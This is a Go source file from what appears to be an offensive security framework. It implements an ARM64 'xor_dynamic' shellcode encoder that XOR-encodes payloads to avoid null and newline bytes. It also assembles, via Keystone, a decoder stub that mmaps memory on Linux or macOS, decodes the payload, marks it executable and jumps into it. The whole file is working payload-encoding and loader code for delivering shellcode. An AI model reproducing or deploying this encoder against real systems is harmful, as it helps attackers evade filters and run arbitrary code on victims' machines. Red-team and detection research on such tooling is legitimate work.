package arm64


import (
	"bytes"
	"crypto/rand"
	"encoding/binary"
	"fmt"
	"strings"

	"github.com/moloch--/go-keystone"
)

var xorDynamicBadchars = map[byte]bool{
	0x00: true,
	0x0a: true,
	0x0d: true,
}

func XorDynamic(data []byte, key []byte) ([]byte, error) {
	if len(data) == 0 {
		return nil, fmt.Errorf("xor_dynamic encoder: empty payload")
	}
	if len(key) == 0 {
		return nil, fmt.Errorf("xor_dynamic encoder: empty key")
	}

	coreKey := key
	var keyTerm byte
	var payloadTerm []byte

	encoded := xorDynamicEncode(data, key)
	explicit := false

	if candidateKey, candidateKeyTerm, candidatePayloadTerm, ok := splitExplicitTerms(data, key); ok {
		coreKey = candidateKey
		keyTerm = candidateKeyTerm
		payloadTerm = candidatePayloadTerm
		encoded = xorDynamicEncode(data, coreKey)
		explicit = true
	}

	if containsBadchars(coreKey, xorDynamicBadchars) {
		return nil, fmt.Errorf("xor_dynamic encoder: key contains badchars")
	}

	if !explicit {
		var err error
		keyTerm, err = selectKeyTerm(coreKey)
		if err != nil {
			return nil, err
		}
		payloadTerm, err = selectPayloadTerm(encoded)
		if err != nil {
			return nil, err
		}
	} else {
		if bytes.IndexByte(coreKey, keyTerm) != -1 {
			return nil, fmt.Errorf("xor_dynamic encoder: key contains key terminator")
		}
		if bytes.Contains(encoded, payloadTerm) {
			return nil, fmt.Errorf("xor_dynamic encoder: encoded payload contains payload terminator")
		}
	}

	stub, err := buildXorDynamicStub(keyTerm, payloadTerm)
	if err != nil {
		return nil, err
	}

	final := make([]byte, 0, len(stub)+len(coreKey)+1+len(encoded)+len(payloadTerm))
	final = append(final, stub...)
	final = append(final, coreKey...)
	final = append(final, keyTerm)
	final = append(final, encoded...)
	final = append(final, payloadTerm...)

	return final, nil
}

func xorDynamicEncode(data []byte, key []byte) []byte {
	encoded := make([]byte, len(data))
	for i := range data {
		encoded[i] = data[i] ^ key[i%len(key)]
	}
	return encoded
}

func splitExplicitTerms(data []byte, key []byte) ([]byte, byte, []byte, bool) {
	if len(key) < 4 {
		return nil, 0, nil, false
	}

	candidateKey := key[:len(key)-3]
	if len(candidateKey) == 0 {
		return nil, 0, nil, false
	}

	keyTerm := key[len(key)-3]
	payloadTerm := key[len(key)-2:]

	if xorDynamicBadchars[keyTerm] || xorDynamicBadchars[payloadTerm[0]] || xorDynamicBadchars[payloadTerm[1]] {
		return nil, 0, nil, false
	}

	if bytes.IndexByte(candidateKey, keyTerm) != -1 {
		return nil, 0, nil, false
	}

	if containsBadchars(candidateKey, xorDynamicBadchars) {
		return nil, 0, nil, false
	}

	encoded := xorDynamicEncode(data, candidateKey)
	if bytes.Contains(encoded, payloadTerm) {
		return nil, 0, nil, false
	}

	return candidateKey, keyTerm, append([]byte{}, payloadTerm...), true
}

func selectKeyTerm(key []byte) (byte, error) {
	for _, b := range allowedDynamicChars() {
		if bytes.IndexByte(key, b) == -1 {
			return b, nil
		}
	}
	return 0, fmt.Errorf("xor_dynamic encoder: key terminator not found")
}

func selectPayloadTerm(encoded []byte) ([]byte, error) {
	allowed := allowedDynamicChars()

	present := make([]bool, 1<<16)
	for i := 0; i+1 < len(encoded); i++ {
		present[int(encoded[i])<<8|int(encoded[i+1])] = true
	}
	for _, first := range allowed {
		for _, second := range allowed {
			if first == second {
				continue
			}
			if !present[int(first)<<8|int(second)] {
				return []byte{first, second}, nil
			}
		}
	}

	for attempts := 0; attempts < 2048; attempts++ {
		term, err := randomDistinctBytes(allowed, 4)
		if err != nil {
			return nil, err
		}
		if !bytes.Contains(encoded, term) {
			return term, nil
		}
	}
	return nil, fmt.Errorf("xor_dynamic encoder: payload terminator not found")
}

func allowedDynamicChars() []byte {
	allowed := make([]byte, 0, 255)
	for i := 1; i <= 255; i++ {
		b := byte(i)
		if xorDynamicBadchars[b] {
			continue
		}
		allowed = append(allowed, b)
	}
	return allowed
}

func randomDistinctBytes(allowed []byte, n int) ([]byte, error) {
	if n <= 0 {
		return nil, fmt.Errorf("xor_dynamic encoder: invalid terminator length %d", n)
	}
	if len(allowed) < n {
		return nil, fmt.Errorf("xor_dynamic encoder: not enough allowed bytes (%d) for %d-byte terminator", len(allowed), n)
	}

	term := make([]byte, 0, n)
	var seen [256]bool
	var r [1]byte
	for len(term) < n {
		if _, err := rand.Read(r[:]); err != nil {
			return nil, err
		}
		b := allowed[int(r[0])%len(allowed)]
		if seen[b] {
			continue
		}
		seen[b] = true
		term = append(term, b)
	}
	return term, nil
}

func buildXorDynamicStub(keyTerm byte, payloadTerm []byte) ([]byte, error) {
	if len(payloadTerm) != 2 && len(payloadTerm) != 4 {
		return nil, fmt.Errorf("xor_dynamic encoder: payload terminator must be 2 or 4 bytes")
	}

	engine, err := keystone.NewEngine(keystone.ARCH_ARM64, keystone.MODE_LITTLE_ENDIAN)
	if err != nil {
		return nil, err
	}
	defer func() { _ = engine.Close() }()

	var payloadLoad string
	var payloadVal uint64
	switch len(payloadTerm) {
	case 2:
		payloadLoad = "ldrh w7, [x9]"
		payloadVal = uint64(binary.LittleEndian.Uint16(payloadTerm))
	case 4:
		payloadLoad = "ldr w7, [x9]"
		payloadVal = uint64(binary.LittleEndian.Uint32(payloadTerm))
	default:
		return nil, fmt.Errorf("xor_dynamic encoder: invalid payload terminator length %d", len(payloadTerm))
	}

	src := strings.Join([]string{
		"adr x19, payload",
		"mov x1, x19",
		"find_key_term:",
		"ldrb w2, [x1], #1",
		fmt.Sprintf("cmp w2, #0x%02X", keyTerm),
		"b.ne find_key_term",
		"mov x20, x1",
		"mov x3, x1",
		"mov x4, x19",
		fmt.Sprintf("movz x10, #0x%X", uint16(payloadVal&0xffff)),
		fmt.Sprintf("movk x10, #0x%X, lsl #16", uint16((payloadVal>>16)&0xffff)),
		fmt.Sprintf("movk x10, #0x%X, lsl #32", uint16((payloadVal>>32)&0xffff)),
		fmt.Sprintf("movk x10, #0x%X, lsl #48", uint16((payloadVal>>48)&0xffff)),

		"mov x9, x3",
		"find_payload_term:",
		payloadLoad,
		"cmp w7, w10",
		"b.eq payload_term_found",
		"add x9, x9, #1",
		"b find_payload_term",
		"payload_term_found:",
		"sub x22, x9, x20",

		"mov x0, #0",
		"mov x1, x22",
		"mov x2, #3",
		"mov x3, #0x1002",
		"mov x4, #-1",
		"mov x5, #0",
		"mov x8, #222",
		fmt.Sprintf("movz x16, #0x%X", uint16(0x020000C5&0xffff)),
		fmt.Sprintf("movk x16, #0x%X, lsl #16", uint16((0x020000C5>>16)&0xffff)),
		fmt.Sprintf("movk x16, #0x%X, lsl #32", uint16((0x020000C5>>32)&0xffff)),
		fmt.Sprintf("movk x16, #0x%X, lsl #48", uint16((0x020000C5>>48)&0xffff)),
		"svc #0",
		"tbnz x0, #63, mmap_linux",
		"b mmap_ok",
		"mmap_linux:",
		"mov x0, #0",
		"mov x1, x22",
		"mov x2, #3",
		"mov x3, #0x22",
		"mov x4, #-1",
		"mov x5, #0",
		"mov x8, #222",
		fmt.Sprintf("movz x16, #0x%X", uint16(0x020000C5&0xffff)),
		fmt.Sprintf("movk x16, #0x%X, lsl #16", uint16((0x020000C5>>16)&0xffff)),
		fmt.Sprintf("movk x16, #0x%X, lsl #32", uint16((0x020000C5>>32)&0xffff)),
		fmt.Sprintf("movk x16, #0x%X, lsl #48", uint16((0x020000C5>>48)&0xffff)),
		"svc #0",
		"mmap_ok:",
		"mov x23, x0",
		"mov x24, x0",
		"mov x3, x20",
		"mov x4, x19",

		"decode_loop:",
		"cmp x3, x9",
		"b.eq decode_done",

		"ldrb w5, [x4], #1",
		fmt.Sprintf("cmp w5, #0x%02X", keyTerm),
		"b.ne have_key",
		"mov x4, x19",
		"ldrb w5, [x4], #1",
		"have_key:",
		"ldrb w6, [x3], #1",
		"eor w6, w6, w5",
		"strb w6, [x24], #1",
		"b decode_loop",

		"decode_done:",
		"mov x0, x23",
		"mov x1, x22",
		"mov x2, #5",
		"mov x8, #226",
		fmt.Sprintf("movz x16, #0x%X", uint16(0x0200004A&0xffff)),
		fmt.Sprintf("movk x16, #0x%X, lsl #16", uint16((0x0200004A>>16)&0xffff)),
		fmt.Sprintf("movk x16, #0x%X, lsl #32", uint16((0x0200004A>>32)&0xffff)),
		fmt.Sprintf("movk x16, #0x%X, lsl #48", uint16((0x0200004A>>48)&0xffff)),
		"svc #0",
		"br x23",
		"payload:",
	}, "\n")

	inst, err := engine.Assemble(src, 0)
	if err != nil {
		return nil, err
	}
	if len(inst) == 0 || len(inst)%4 != 0 {
		return nil, fmt.Errorf("xor_dynamic encoder: unexpected stub length %d", len(inst))
	}
	return inst, nil
}

func containsBadchars(data []byte, badchars map[byte]bool) bool {
	for _, b := range data {
		if badchars[b] {
			return true
		}
	}
	return false
}
